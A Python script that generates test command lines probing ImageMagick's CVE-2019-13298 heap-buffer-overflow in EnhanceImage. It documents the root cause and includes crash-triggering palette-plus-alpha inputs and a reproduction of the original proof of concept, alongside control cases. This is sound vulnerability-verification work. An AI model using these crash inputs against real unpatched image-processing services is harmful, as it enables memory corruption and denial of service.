#!/usr/bin/env python3
"""Generate probe cases for imagemagick.cve-2019-13298 (topic prefix enhpx_).

Each case is a `magick` command line that probes the invariant:

  EnhanceImage (MagickCore/enhance.c) clones the input into enhance_image,
  forces enhance_image to DirectClass (SetImageStorageClass), then fills
  enhance_image pixel by pixel.  The destination pixel q is a pixel of
  enhance_image, so every channel offset used to write q must come from
  enhance_image's own channel map; the offset must be < the number of
  pixel channels of enhance_image.  The base code writes q with
  SetPixelViaPixelInfo(image,&pixel,q), using the source image's channel
  map; when the source image is PseudoClass (has a colormap / an index
  channel) and carries an alpha (or black) channel, forcing the clone to
  DirectClass drops the index channel, so the clone has fewer pixel
  channels than the source, and the source's alpha/black offset lands at
  or past the end of q's allocation -- a heap-buffer-overflow write (the
  reported CWE-787 at the last row).  The developer patch writes q with
  enhance_image's map instead.

Classification by the runner: ASAN if an AddressSanitizer report appears,
else OK.  The overflow is at the last pixel of the last row and is
independent of image size, so cases use small canvases.

Writes scripts/enhpx_cases.tsv: `<case>\t<magick-args>` per line.
"""
from pathlib import Path

OUT = Path(__file__).resolve().parent / "enhpx_cases.tsv"

cases = []

# Family type: storage class x alpha at -enhance time, fixed 8x8 canvas.
# Crash iff PseudoClass (colormap) AND an alpha/black channel is present.
cases += [
    ("type_direct_rgb",     "-size 8x8 xc:red -enhance /tmp/o.miff"),
    ("type_direct_rgba",    "-size 8x8 xc:red -alpha set -enhance /tmp/o.miff"),
    ("type_palette_noalpha","-size 8x8 xc:red -type palette -enhance /tmp/o.miff"),
    ("type_palette_alpha",  "-size 8x8 xc:red -alpha set -type palette -enhance /tmp/o.miff"),
    ("type_gray",           "-size 8x8 xc:gray50 -type grayscale -enhance /tmp/o.miff"),
    ("type_cmyk",           "-size 8x8 xc:red -colorspace CMYK -enhance /tmp/o.miff"),
]

# Family ns: the PoC's palette source magick:netscape (a colormapped image).
cases += [
    ("ns_plain",     "magick:netscape -enhance /tmp/o.miff"),
    ("ns_shear",     "-seed 0 magick:netscape -shear 40 -enhance /tmp/o.miff"),
    ("ns_alpha",     "magick:netscape -alpha set -enhance /tmp/o.miff"),
    ("ns_truecolor", "magick:netscape -type truecolor -enhance /tmp/o.miff"),
    ("ns_poc",       "-seed 0 ( magick:netscape -random-threshold 66x4 "
                     "-resize 72%+20-45 ) ( magick:netscape -shear 40 "
                     "-enhance ) /tmp/o.miff"),
]

# Family size: the overflow is at the last row and independent of size;
# palette+alpha crashes at 1x1 and at 64x64, direct is safe at any size.
cases += [
    ("size_1x1_pa",     "-size 1x1 xc:red -alpha set -type palette -enhance /tmp/o.miff"),
    ("size_64x64_pa",   "-size 64x64 xc:red -alpha set -type palette -enhance /tmp/o.miff"),
    ("size_64x64_direct","-size 64x64 xc:red -enhance /tmp/o.miff"),
]

# Family ctl: controls.  Other callers of SetPixelViaPixelInfo write into
# their own image's buffer (ClutImage, shear, decorate frame/border), so a
# palette+alpha input does not overflow them; and non-enhance operators on
# the crashing input are safe.
cases += [
    ("ctl_shear",   "-seed 0 magick:netscape -shear 40 /tmp/o.miff"),
    ("ctl_clut",    "-size 8x8 xc:red -alpha set -type palette "
                    "( -size 8x8 gradient: ) -clut /tmp/o.miff"),
    ("ctl_border",  "-size 8x8 xc:red -alpha set -type palette -bordercolor blue -border 2 /tmp/o.miff"),
    ("ctl_frame",   "-size 8x8 xc:red -alpha set -type palette -frame 2 /tmp/o.miff"),
    ("ctl_resize",  "-size 8x8 xc:red -alpha set -type palette -resize 50% /tmp/o.miff"),
    ("ctl_write",   "-size 8x8 xc:red -alpha set -type palette /tmp/o.miff"),
]

lines = [f"{n}\t{a}" for n, a in cases]
OUT.write_text("\n".join(lines) + "\n")
print(f"wrote {OUT} ({len(cases)} cases)")
